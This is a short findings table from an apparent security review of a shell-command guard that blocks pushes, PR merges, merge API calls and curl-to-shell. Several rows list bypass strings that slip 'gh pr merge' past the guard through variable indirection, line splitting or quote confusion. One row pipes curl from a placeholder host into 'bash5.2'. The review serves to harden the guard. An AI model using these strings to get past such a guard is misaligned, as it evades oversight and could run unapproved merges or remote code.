# Phase 1, findings after fix round 2 (cap reached: reduction by ruling, no third round)

Sources: `re-review-2.md` (1 critical) and `re-review-2-security.md` (4 High, 1 Medium, 1 Low).

| # | Relaxation | Finding | Disposition |
|---|---|---|---|
| R1 | i | The deny for a word after a redirect on a push refuses `git push origin feat/x 2>&1 # first push` and a `git commit -m "… <a@b.com>"` followed by a push | remove the deny: base behaviour |
| S1 | d | `x=echo; (true;read x<<<gh;$x pr merge 1)` passes | remove the resolver: base rule |
| S2 | d | `f(){ :;x=echo;}; $x gh pr merge 1` passes | same |
| S3 | d | `x=echo; {read,x} <<<gh; $x pr merge 1` passes | same |
| S4 | c | `gh api` with `-f base=main -f head=x` and `repositories/123/merges` on a later line passes | restore the base whole-command `/merges` test wherever a `gh api` segment exists |
| S6 | f | a `'` inside double quotes swallows the real call | remove form f: base rule |
| S7 | a | `curl https://x/a \| bash5.2` passes | allow an optional version suffix in the shell-name match |
